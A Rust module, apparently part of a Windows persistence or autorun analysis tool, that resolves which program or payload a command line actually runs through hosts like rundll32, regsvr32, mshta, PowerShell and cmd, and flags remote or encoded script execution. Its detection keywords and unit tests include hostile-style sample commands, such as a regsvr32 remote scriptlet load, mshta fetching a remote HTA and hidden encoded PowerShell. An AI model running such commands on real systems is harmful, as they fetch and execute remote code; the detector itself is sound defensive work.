use std::path::{Path, PathBuf};

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Target {
    pub program: PathBuf,
    pub payload: PathBuf,
    pub host: Option<String>,
    pub note: Option<String>,
}

const PROGRAM_EXT: &[&str] =
    &["exe", "com", "bat", "cmd", "scr", "pif", "dll", "sys", "vbs", "vbe", "js", "jse", "wsf", "ps1", "hta", "cpl"];

pub fn resolve(command: &str) -> Option<Target> {
    resolve_with(command, &|v| std::env::var(v).ok(), &|p| p.is_file())
}

pub fn resolve_with(
    command: &str,
    env: &dyn Fn(&str) -> Option<String>,
    exists: &dyn Fn(&Path) -> bool,
) -> Option<Target> {
    resolve_inner(command, env, exists, 0)
}

fn resolve_inner(
    command: &str,
    env: &dyn Fn(&str) -> Option<String>,
    exists: &dyn Fn(&Path) -> bool,
    depth: usize,
) -> Option<Target> {
    let expanded = expand_env(command, env);
    let text = normalize_prefix(expanded.trim(), env);
    if text.is_empty() {
        return None;
    }
    let (program, rest) = first_program(&text, exists);
    if program.is_empty() {
        return None;
    }
    let program = locate(&program, env, exists, "exe");
    let rest = rest.trim();
    let base = file_stem_lower(&program);
    let mut target = Target { program: program.clone(), payload: program.clone(), host: None, note: None };
    let host = |t: &mut Target, payload: Option<PathBuf>, note: Option<&str>| {
        t.host = Some(base.clone());
        if let Some(p) = payload {
            t.payload = p;
        }
        t.note = note.map(str::to_string);
    };
    match base.as_str() {
        "rundll32" => {
            let lower = rest.to_ascii_lowercase();
            if lower.contains("javascript:") || lower.contains("vbscript:") {
                host(&mut target, None, Some("runs inline script through rundll32"));
            } else {
                let dll = take_until_comma(rest);
                let payload = (!dll.is_empty()).then(|| locate(&dll, env, exists, "dll"));
                host(&mut target, payload, None);
            }
        }
        "regsvr32" => {
            let args = split_args(rest);
            let remote = args.iter().any(|a| {
                let l = a.to_ascii_lowercase();
                l.starts_with("/i:") && (l.contains("http:") || l.contains("https:"))
            });
            let dll = args.iter().find(|a| !a.starts_with('/') && !a.starts_with('-'));
            let payload = dll.map(|d| locate(d, env, exists, "dll"));
            host(&mut target, payload, remote.then_some("loads a remote scriptlet through regsvr32"));
        }
        "wscript" | "cscript" => {
            let args = split_args(rest);
            let script = args.iter().find(|a| !a.starts_with('/') && !a.starts_with("//"));
            let payload = script.map(|s| locate(s, env, exists, "vbs"));
            host(&mut target, payload, None);
        }
        "mshta" => {
            let args = split_args(rest);
            match args.first() {
                Some(a) if is_url_or_inline(a) => {
                    host(&mut target, None, Some("runs remote or inline script with mshta"))
                }
                Some(a) => host(&mut target, Some(locate(a, env, exists, "hta")), None),
                None => host(&mut target, None, None),
            }
        }
        "powershell" | "pwsh" => {
            let args = split_args(rest);
            let lower: Vec<String> = args.iter().map(|a| a.to_ascii_lowercase()).collect();
            let file = lower.iter().position(|a| a == "-file" || a == "-f").and_then(|i| args.get(i + 1));
            let encoded = lower.iter().any(|a| matches!(a.as_str(), "-e" | "-ec" | "-enc" | "-encodedcommand"));
            let joined = lower.join(" ");
            let downloads = ["downloadstring", "downloadfile", "invoke-webrequest", "iwr ", "iex", "invoke-expression"]
                .iter()
                .any(|k| joined.contains(k));
            let note = if encoded {
                Some("runs encoded PowerShell")
            } else if downloads {
                Some("downloads and runs code with PowerShell")
            } else {
                None
            };
            let payload = file.map(|f| locate(f, env, exists, "ps1"));
            host(&mut target, payload, note);
        }
        "cmd" | "conhost" => {
            let inner = if base == "cmd" { after_cmd_switch(rest) } else { after_conhost_flags(rest) };
            match inner.filter(|_| depth < 3).and_then(|i| resolve_inner(&i, env, exists, depth + 1)) {
                Some(t) => {
                    target.payload = t.payload;
                    target.host = Some(t.host.unwrap_or(base.clone()));
                    target.note = t.note;
                }
                None => host(&mut target, None, None),
            }
        }
        _ => {}
    }
    Some(target)
}

fn is_url_or_inline(arg: &str) -> bool {
    let l = arg.to_ascii_lowercase();
    ["http:", "https:", "javascript:", "vbscript:", "about:", "\\\\"].iter().any(|p| l.starts_with(p))
}

fn file_stem_lower(p: &Path) -> String {
    p.file_stem().map(|s| s.to_string_lossy().to_ascii_lowercase()).unwrap_or_default()
}

pub const MAX_EXPANDED: usize = 64 * 1024;

pub fn expand_env(s: &str, env: &dyn Fn(&str) -> Option<String>) -> String {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(start) = rest.find('%').filter(|_| out.len() < MAX_EXPANDED) {
        out.push_str(&rest[..start]);
        let after = &rest[start + 1..];
        match after.find('%') {
            Some(end) if end > 0 && !after[..end].contains(' ') => {
                let name = &after[..end];
                match env(name) {
                    Some(v) => out.push_str(&v),
                    None => {
                        out.push('%');
                        out.push_str(name);
                        out.push('%');
                    }
                }
                rest = &after[end + 1..];
            }
            _ => {
                out.push('%');
                rest = after;
            }
        }
    }
    out.push_str(rest);
    out
}

fn system_root(env: &dyn Fn(&str) -> Option<String>) -> String {
    env("SystemRoot").or_else(|| env("windir")).unwrap_or_else(|| r"C:\Windows".into())
}

fn strip_prefix_ci<'a>(s: &'a str, prefix: &str) -> Option<&'a str> {
    (s.len() >= prefix.len() && s.is_char_boundary(prefix.len()) && s[..prefix.len()].eq_ignore_ascii_case(prefix))
        .then(|| &s[prefix.len()..])
}

fn normalize_prefix(s: &str, env: &dyn Fn(&str) -> Option<String>) -> String {
    let (quoted, inner) = match s.strip_prefix('"') {
        Some(rest) => (true, rest),
        None => (false, s),
    };
    let inner = inner.strip_prefix(r"\??\").unwrap_or(inner);
    let fixed = if let Some(rest) = strip_prefix_ci(inner, r"\SystemRoot\") {
        format!(r"{}\{rest}", system_root(env))
    } else if strip_prefix_ci(inner, r"System32\").is_some() || strip_prefix_ci(inner, r"SysWOW64\").is_some() {
        format!(r"{}\{inner}", system_root(env))
    } else {
        inner.to_string()
    };
    if quoted {
        format!("\"{fixed}")
    } else {
        fixed
    }
}

fn has_program_ext(p: &str) -> bool {
    Path::new(p)
        .extension()
        .map(|e| e.to_string_lossy().to_ascii_lowercase())
        .is_some_and(|e| PROGRAM_EXT.contains(&e.as_str()))
}

const MAX_CUTS: usize = 128;

fn first_program(s: &str, exists: &dyn Fn(&Path) -> bool) -> (String, String) {
    if let Some(rest) = s.strip_prefix('"') {
        return match rest.find('"') {
            Some(end) => (rest[..end].trim().to_string(), rest[end + 1..].to_string()),
            None => (rest.trim().to_string(), String::new()),
        };
    }
    let mut cuts: Vec<usize> = s.match_indices(' ').map(|(i, _)| i).collect();
    if cuts.len() > MAX_CUTS {
        cuts.truncate(MAX_CUTS);
    } else {
        cuts.push(s.len());
    }
    let first_token = &s[..cuts[0]];
    if !first_token.contains(['\\', '/', ':']) {
        return (first_token.to_string(), s[cuts[0]..].to_string());
    }
    for &i in &cuts {
        let prefix = s[..i].trim_end();
        if prefix.is_empty() {
            continue;
        }
        let p = Path::new(prefix);
        let looks_like_path = prefix.contains('\\') || prefix.contains('/');
        if looks_like_path && (exists(p) || (p.extension().is_none() && exists(&p.with_extension("exe")))) {
            return (prefix.to_string(), s[i..].to_string());
        }
    }
    for &i in &cuts {
        let prefix = s[..i].trim_end();
        if has_program_ext(prefix) {
            return (prefix.to_string(), s[i..].to_string());
        }
    }
    let i = cuts[0];
    (s[..i].to_string(), s[i..].to_string())
}

fn locate(program: &str, env: &dyn Fn(&str) -> Option<String>, exists: &dyn Fn(&Path) -> bool, ext: &str) -> PathBuf {
    let program = program.trim().trim_matches('"');
    let p = Path::new(program);
    let bare = !program.contains('\\') && !program.contains('/') && !program.contains(':');
    let candidates = |base: &Path| -> Vec<PathBuf> {
        let mut c = vec![base.to_path_buf()];
        if base.extension().is_none() {
            c.push(base.with_extension(ext));
            if ext != "exe" {
                c.push(base.with_extension("exe"));
            }
        }
        c
    };
    if !bare {
        return candidates(p).into_iter().find(|c| exists(c)).unwrap_or_else(|| p.to_path_buf());
    }
    let root = system_root(env);
    let mut dirs = vec![PathBuf::from(&root).join("System32"), PathBuf::from(&root)];
    if let Some(path) = env("PATH") {
        dirs.extend(path.split(';').filter(|d| !d.trim().is_empty()).map(|d| PathBuf::from(d.trim())));
    }
    for d in &dirs {
        for c in candidates(&d.join(program)) {
            if exists(&c) {
                return c;
            }
        }
    }
    let fallback = PathBuf::from(&root).join("System32").join(program);
    if fallback.extension().is_none() {
        fallback.with_extension(ext)
    } else {
        fallback
    }
}

fn take_until_comma(rest: &str) -> String {
    let rest = rest.trim();
    if let Some(r) = rest.strip_prefix('"') {
        return r.split('"').next().unwrap_or("").trim().to_string();
    }
    rest.split(',').next().unwrap_or("").trim().to_string()
}

fn after_cmd_switch(rest: &str) -> Option<String> {
    let lower = rest.to_ascii_lowercase();
    let bytes = lower.as_bytes();
    let mut i = 0;
    while let Some(pos) = lower[i..].find('/') {
        let at = i + pos;
        let next = bytes.get(at + 1).copied();
        let after = bytes.get(at + 2).copied();
        if matches!(next, Some(b'c') | Some(b'k') | Some(b'r'))
            && after.is_none_or(|b| b == b' ' || b == b'"' || b == b'\t')
        {
            let mut inner = rest[at + 2..].trim().to_string();
            if inner.len() >= 2 && inner.starts_with('"') && inner.ends_with('"') {
                let stripped = inner[1..inner.len() - 1].to_string();
                if stripped.matches('"').count().is_multiple_of(2) {
                    inner = stripped;
                }
            }
            let first = inner.split(['&', '|']).next().unwrap_or("").trim().to_string();
            let first = strip_start(&first);
            return (!first.is_empty()).then_some(first);
        }
        i = at + 1;
    }
    None
}

fn strip_start(s: &str) -> String {
    let Some(mut rest) = strip_prefix_ci(s, "start ").map(str::trim_start) else { return s.to_string() };
    if let Some(r) = rest.strip_prefix('"') {
        rest = r.split_once('"').map(|(_, after)| after.trim_start()).unwrap_or("");
    }
    while rest.starts_with('/') {
        rest = rest.split_once(' ').map(|(_, r)| r.trim_start()).unwrap_or("");
    }
    rest.to_string()
}

fn after_conhost_flags(rest: &str) -> Option<String> {
    let mut s = rest.trim();
    while s.starts_with("--") {
        s = s.split_once(' ').map(|(_, r)| r.trim()).unwrap_or("");
    }
    (!s.is_empty()).then(|| s.to_string())
}

pub fn split_args(s: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut quoted = false;
    let mut any = false;
    for ch in s.chars() {
        match ch {
            '"' => {
                quoted = !quoted;
                any = true;
            }
            c if c.is_whitespace() && !quoted => {
                if any || !cur.is_empty() {
                    out.push(std::mem::take(&mut cur));
                    any = false;
                }
            }
            c => cur.push(c),
        }
    }
    if any || !cur.is_empty() {
        out.push(cur);
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashSet;

    fn env(name: &str) -> Option<String> {
        match name.to_ascii_lowercase().as_str() {
            "systemroot" | "windir" => Some(r"C:\Windows".into()),
            "appdata" => Some(r"C:\Users\u\AppData\Roaming".into()),
            "localappdata" => Some(r"C:\Users\u\AppData\Local".into()),
            "programfiles" => Some(r"C:\Program Files".into()),
            "path" => Some(r"C:\Windows\System32;C:\Windows".into()),
            _ => None,
        }
    }

    fn files() -> HashSet<String> {
        [
            r"C:\Windows\System32\rundll32.exe",
            r"C:\Windows\System32\regsvr32.exe",
            r"C:\Windows\System32\wscript.exe",
            r"C:\Windows\System32\cmd.exe",
            r"C:\Windows\System32\mshta.exe",
            r"C:\Windows\System32\shell32.dll",
            r"C:\Windows\System32\svchost.exe",
            r"C:\Windows\System32\drivers\acpi.sys",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            r"C:\Program Files\Some App\app.exe",
            r"C:\Users\u\AppData\Roaming\evil\payload.dll",
            r"C:\Users\u\AppData\Roaming\evil\run.vbs",
            r"C:\Users\u\AppData\Local\Tool\tool.exe",
        ]
        .iter()
        .map(|s| s.to_ascii_lowercase())
        .collect()
    }

    fn res(cmd: &str) -> Target {
        let set = files();
        resolve_with(cmd, &env, &|p: &Path| set.contains(&p.to_string_lossy().to_ascii_lowercase())).unwrap()
    }

    fn lower(p: &Path) -> String {
        p.to_string_lossy().to_ascii_lowercase()
    }

    #[test]
    fn quoted_program_with_arguments() {
        let t = res(r#""C:\Program Files\Some App\app.exe" --minimized"#);
        assert_eq!(lower(&t.payload), r"c:\program files\some app\app.exe");
        assert!(t.host.is_none());
    }

    #[test]
    fn unquoted_program_with_spaces_and_arguments() {
        let t = res(r"C:\Program Files\Some App\app.exe /background");
        assert_eq!(lower(&t.payload), r"c:\program files\some app\app.exe");
    }

    #[test]
    fn environment_variables_are_expanded() {
        let t = res(r"%LOCALAPPDATA%\Tool\tool.exe -silent");
        assert_eq!(lower(&t.payload), r"c:\users\u\appdata\local\tool\tool.exe");
        assert_eq!(expand_env("%NOPE%\\x", &env), "%NOPE%\\x");
        assert_eq!(expand_env("100% sure", &env), "100% sure");
    }

    #[test]
    fn rundll32_target_is_the_dll() {
        let t = res(r#"rundll32.exe "%APPDATA%\evil\payload.dll",DllMain"#);
        assert_eq!(lower(&t.payload), r"c:\users\u\appdata\roaming\evil\payload.dll");
        assert_eq!(lower(&t.program), r"c:\windows\system32\rundll32.exe");
        assert_eq!(t.host.as_deref(), Some("rundll32"));
        let t = res(r"C:\Windows\System32\rundll32.exe shell32.dll,Control_RunDLL");
        assert_eq!(lower(&t.payload), r"c:\windows\system32\shell32.dll");
        let t = res(r"rundll32 javascript:alert(1)");
        assert!(t.note.is_some());
    }

    #[test]
    fn regsvr32_skips_switches() {
        let t = res(r"regsvr32 /s /n C:\Users\u\AppData\Roaming\evil\payload.dll");
        assert_eq!(lower(&t.payload), r"c:\users\u\appdata\roaming\evil\payload.dll");
        let t = res(r"regsvr32 /s /n /u /i:http://x.example/a.sct scrobj.dll");
        assert!(t.note.unwrap().contains("remote"));
    }

    #[test]
    fn script_hosts_and_cmd_chains() {
        let t = res(r#"wscript.exe //B "C:\Users\u\AppData\Roaming\evil\run.vbs""#);
        assert_eq!(lower(&t.payload), r"c:\users\u\appdata\roaming\evil\run.vbs");
        let t = res(r#"cmd.exe /c start "" /min wscript //E:vbscript C:\Users\u\AppData\Roaming\evil\run.vbs & exit"#);
        assert_eq!(lower(&t.program), r"c:\windows\system32\cmd.exe");
        assert_eq!(lower(&t.payload), r"c:\users\u\appdata\roaming\evil\run.vbs");
        assert_eq!(t.host.as_deref(), Some("wscript"));
        let t = res(r"cmd /c C:\Users\u\AppData\Local\Tool\tool.exe --x & exit");
        assert_eq!(lower(&t.payload), r"c:\users\u\appdata\local\tool\tool.exe");
        let t = res(r"mshta https://bad.example/x.hta");
        assert!(t.note.is_some());
    }

    #[test]
    fn powershell_encoded_and_file() {
        let t = res(r"powershell.exe -nop -w hidden -enc SQBFAFgA");
        assert_eq!(t.note.as_deref(), Some("runs encoded PowerShell"));
        let t = res(
            r#"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -File "C:\Users\u\AppData\Roaming\evil\run.vbs""#,
        );
        assert_eq!(lower(&t.payload), r"c:\users\u\appdata\roaming\evil\run.vbs");
    }

    #[test]
    fn service_image_paths() {
        let t = res(r"%SystemRoot%\system32\svchost.exe -k netsvcs -p");
        assert_eq!(lower(&t.payload), r"c:\windows\system32\svchost.exe");
        let t = res(r"\SystemRoot\System32\drivers\ACPI.sys");
        assert_eq!(lower(&t.payload), r"c:\windows\system32\drivers\acpi.sys");
        let t = res(r"System32\drivers\acpi.sys");
        assert_eq!(lower(&t.payload), r"c:\windows\system32\drivers\acpi.sys");
        let t = res(r"\??\C:\Windows\System32\drivers\acpi.sys");
        assert_eq!(lower(&t.payload), r"c:\windows\system32\drivers\acpi.sys");
    }

    #[test]
    fn unknown_paths_still_resolve_by_extension() {
        let t = res(r"C:\Missing Dir\thing.exe -a -b");
        assert_eq!(lower(&t.payload), r"c:\missing dir\thing.exe");
        assert!(resolve_with("   ", &env, &|_| false).is_none());
    }

    #[test]
    fn splits_quoted_arguments() {
        assert_eq!(split_args(r#"a "b c" d"#), vec!["a", "b c", "d"]);
        assert_eq!(split_args(r#""" x"#), vec!["", "x"]);
    }
}
